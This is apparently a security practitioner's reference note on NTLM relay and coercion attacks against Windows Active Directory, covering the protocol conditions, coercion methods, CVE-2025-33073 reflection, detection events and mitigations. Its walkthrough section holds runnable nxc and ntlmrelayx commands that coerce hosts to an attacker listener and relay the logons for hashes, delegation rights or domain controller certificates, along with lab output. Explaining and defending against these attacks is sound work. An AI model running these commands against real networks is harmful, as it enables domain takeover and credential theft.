---
title: "NTLM Relay and Coercion"
created: 2026-12-24
updated: 2026-12-24
type: technique
tags: [technique, active-directory, windows, network, ntlm]
---

In an **NTLM relay** you sit between a client and a server, pass the client's NTLM messages on, and end up with a session on the server in the client's name. **Coercion** supplies the client: an RPC call that makes a Windows host, often a domain controller, log on to you.

Nothing is cracked, and password strength plays no part. What decides the outcome is one setting on the target: does it tie the logon to the connection, by **signing** or by **channel binding**?

---

## How the Relay Works

NTLM proves that the client knows a hash by answering a random challenge. The answer says nothing about the connection it travels on, so it can be carried over to another one.

![NTLM relay: the attacker passes NEGOTIATE, CHALLENGE and AUTHENTICATE between a victim and a server and ends up with the session](../../../Attachments/figures/ntlm-relay-flow.svg)

What you can do next depends on the rights of the relayed account on that target. A normal user relayed to a file server gives you that user's shares. A local admin gives you the machine.

## What Has to Be True

| Condition | Check |
| --- | --- |
| The victim can be made to use NTLM | Poisoning, a link, or coercion |
| The target accepts NTLM | Not blocked by a *Restrict NTLM* policy |
| The target doesn't bind the session | SMB signing not **required**, LDAP signing or channel binding not enforced, EPA not **required** |
| The account has rights there | Membership, ownership, enrollment rights |
| Victim and target are different hosts | Except for reflection bugs, see below |

### Which source goes to which target

The client's protocol matters as much as the target's setting:

| Victim speaks | Target | Works when |
| --- | --- | --- |
| **SMB** | SMB | The target doesn't require signing |
| **SMB** | LDAP or LDAPS | Not with NTLMv2. SMB clients ask for signing inside NTLM, a DC then insists on it, and an integrity code (MIC) stops you from clearing the flag |
| **HTTP / WebDAV** | LDAP | The DC doesn't require LDAP signing |
| **HTTP / WebDAV** | LDAPS | The DC doesn't enforce channel binding |
| **SMB or HTTP** | AD CS web enrollment | Plain HTTP, or HTTPS without EPA (**ESC8**) |
| **SMB or HTTP** | AD CS over RPC | The CA doesn't enforce encrypted requests (**ESC11**) |

`ntlmrelayx` says so itself when it meets the second row: *"The client requested signing. Relaying to LDAP will not work! (This usually happens when relaying from SMB to LDAP)"*. That is why an HTTP logon from the **WebClient** service is worth more than an SMB one. The service is installed on desktops but isn't running by default, and coercing a computer account doesn't start it. A user who opens a folder with a prepared file in it can. Once it runs, a path such as `\\HOST@80\x` makes Windows use WebDAV instead of SMB. Use a short name without dots for `HOST`: Windows places such names in the intranet zone and logs on to them by itself, which it doesn't do for an IP address.

---

## Getting a Victim

### Poisoning

Answer the **LLMNR**, **NBT-NS** or **mDNS** questions a host asks when DNS has no answer. You get whoever makes a mistake, usually users. See [[Name Resolution]].

### Coercion

You choose the host, and you get its **machine account**.

![PrinterBug: a call to the Print Spooler makes the domain controller authenticate to the attacker as its machine account](../../../Attachments/figures/spooler-coercion.svg)

| Name | Protocol | Pipe | Depends on |
| --- | --- | --- | --- |
| **PrinterBug** | MS-RPRN | `spoolss` | Print Spooler running |
| **PetitPotam** | MS-EFSR | `efsrpc`, also `lsarpc` and others | Needed no credentials against DCs until **CVE-2021-36942** (August 2021). With a domain account other functions still work |
| **DFSCoerce** | MS-DFSNM | `netdfs` | DFS Namespaces |
| **ShadowCoerce** | MS-FSRVP | `FssagentRpc` | File Server VSS Agent |

These functions are legitimate. Microsoft fixes single calls and points to protecting the **relay target** instead.

---

## Walkthrough

```bash
# 1. Find targets: hosts that don't require SMB signing
nxc smb 192.0.2.0/24 --gen-relay-list targets.txt

# 2. Which hosts can be coerced, and where does WebClient run?
nxc smb 192.0.2.10 -u anna -p 'PASS' -M coerce_plus
nxc smb 192.0.2.0/24 -u anna -p 'PASS' -M webdav

# 3. Relay everything that arrives and keep the sessions behind a SOCKS proxy
ntlmrelayx.py -tf targets.txt -smb2support -socks

# 4. Trigger the logon
nxc smb 192.0.2.10 -u anna -p 'PASS' -M coerce_plus -o LISTENER=192.0.2.66 METHOD=PrinterBug
```

Step 4 only pays off over SMB if the coerced **computer account** is a local admin on one of the targets. For a coerced DC, relay to AD CS instead. The SOCKS setup in step 3 is worth more with users caught by poisoning.

What to aim `ntlmrelayx` at:

| Target | Options | Result |
| --- | --- | --- |
| `smb://HOST` | none, `-c CMD`, `-socks` | SAM hashes, a command, or a reusable session. Needs local admin rights |
| `ldaps://DC` | `--delegate-access` | RBCD on the relayed computer. See [[Windows AD Privilege Escalation]] |
| `ldap://DC` | `--shadow-credentials` | A key on the relayed account. A computer may add its own key only while it has none. See [[WHfB]] |
| `http://CA/certsrv/certfnsh.asp` | `--adcs --template DomainController` | A certificate for the DC. See [[AD CS Attacks (ESC1 to ESC17)]] |

### A logon that "succeeds" and is still useless

This is a local test with `ntlmrelayx` 0.13.1 and a Samba 4.19 server. With signing optional:

```text
| smb2-security-mode:
|_    Message signing enabled but not required

[*] (SMB): Authenticating connection from LAB/JMARSH@192.0.2.20 against smb://192.0.2.30 SUCCEED [1]
# cat q4.txt
quarterly figures, lab sample
```

With signing required:

```text
|_    Message signing enabled and required

[-] Signing is required, attack won't work unless using -remove-target / --remove-mic
[*] (SMB): Authenticating connection from LAB/JMARSH@192.0.2.20 against smb://192.0.2.30 SUCCEED [1]
[-] ... STATUS_ACCESS_DENIED
```

![With signing required the relayed logon is accepted, but the attacker has no session key and every later request is refused](../../../Attachments/figures/ntlm-relay-signing-required.svg)

`SUCCEED` only means that the target accepted the credentials. In a report, claim a relay when you did something with the session.

---

## Reflection: Relaying a Host to Itself

Windows has long blocked sending a host's logon back to the same host. **CVE-2025-33073**, patched on June 10, 2025, broke that for SMB. An attacker with any domain account registered a DNS name with extra target data hidden in it, coerced the host to that name, and the host treated the connection as local. The session ran as **SYSTEM**. It is in CISA's list of exploited vulnerabilities.

- **Needed** — a domain account that can add DNS records (the default), and a host without the June 2025 updates
- **SMB signing isn't a complete answer** — it stops the reflection back to SMB, which is the case Synacktiv described. Depth Security later reflected SMB to LDAPS on an unpatched DC that enforced both signing and channel binding, so the patch is the fix

Kerberos can be relayed too, where the attacker can control the service name the client asks a ticket for. Turning NTLM off removes the easy path, not the class of attack.

---

## Defaults Today

| Protection | Required by default on |
| --- | --- |
| **SMB signing, server side** | Domain controllers. Windows 11 24H2 Pro, Enterprise and Education. Not Server 2025 member servers |
| **LDAP signing** | New Server 2025 domains. An upgraded DC keeps an existing signing policy, and requires signing if there was none |
| **LDAP channel binding** | Nowhere. New Server 2025 domains use *When supported*, older ones *Never* |
| **EPA on AD CS web enrollment** | Nowhere. Server 2025 uses *When supported*, older ones have it off |

*When supported* rejects a wrong token but accepts a client that sends none.

## Detection

- **Machine accounts from the wrong address** — event **4624**, logon type 3, package `NTLM`, account name ending in `$`, and a source IP that doesn't belong to that computer
- **Coercion** — event **5145** (detailed file share auditing) for `spoolss`, `efsrpc`, `lsarpc`, `netdfs` or `FssagentRpc`, followed within seconds by a logon of the server's own machine account from the same source
- **Certificates** — event **4887** on the CA for a domain controller account at a time when no renewal was due
- **LDAP** — events **2889** (unsigned binds) and **3039** (failed channel binding). Both need the *16 LDAP Interface Events* diagnostic level at 2. See [[LDAP]]

## Mitigation

1. **Require SMB signing** on every server and client. *Enabled* is not enough, see [[SMB Protocol]]
2. **Require LDAP signing and set channel binding to *Always***. Each covers a path that the other leaves open
3. **Set Extended Protection to *Required*** on AD CS web enrollment and allow only HTTPS, or remove the role
4. **Turn off what makes victims** — LLMNR, NetBIOS over TCP/IP, WebClient, and the Print Spooler on DCs
5. **Restrict NTLM** where nothing depends on it anymore, and put privileged accounts in **Protected Users**, whose members can't use NTLM
6. **Disable NTLMv1**, which has no integrity code and reopens SMB to LDAP

---

## Related Notes

- [[NTLM (NT LAN Manager)]]
- [[AD CS Attacks (ESC1 to ESC17)]]
- [[Name Resolution]]
- [[SMB Protocol]]
- [[LDAP]]
- [[Windows Print Spooler Service]]
- [[Windows AD Privilege Escalation]]

## References

- [SpecterOps: The Renaissance of NTLM Relay Attacks](https://specterops.io/blog/2025/04/08/the-renaissance-of-ntlm-relay-attacks-everything-you-need-to-know/)
- [Synacktiv: analysis of CVE-2025-33073 (NTLM reflection)](https://synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [Depth Security: Using NTLM reflection to own Active Directory](https://www.depthsecurity.com/blog/using-ntlm-reflection-to-own-active-directory/)
- [Microsoft: LDAP signing for Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing)
- [Microsoft MSRC: Mitigating NTLM relay attacks by default](https://www.microsoft.com/en-us/msrc/blog/2024/12/mitigating-ntlm-relay-attacks-by-default)
- [Microsoft: KB5005413, NTLM relay to AD CS](https://support.microsoft.com/en-us/topic/kb5005413-mitigating-ntlm-relay-attacks-on-active-directory-certificate-services-ad-cs-3612b773-4043-4aa9-b23d-b87910cd3429)
- [Coercer: README](https://github.com/p0dalirius/Coercer)
- [Elastic detection rules: machine account relay over SMB](https://github.com/elastic/detection-rules/blob/main/rules/windows/credential_access_machine_account_smb_relay.toml)
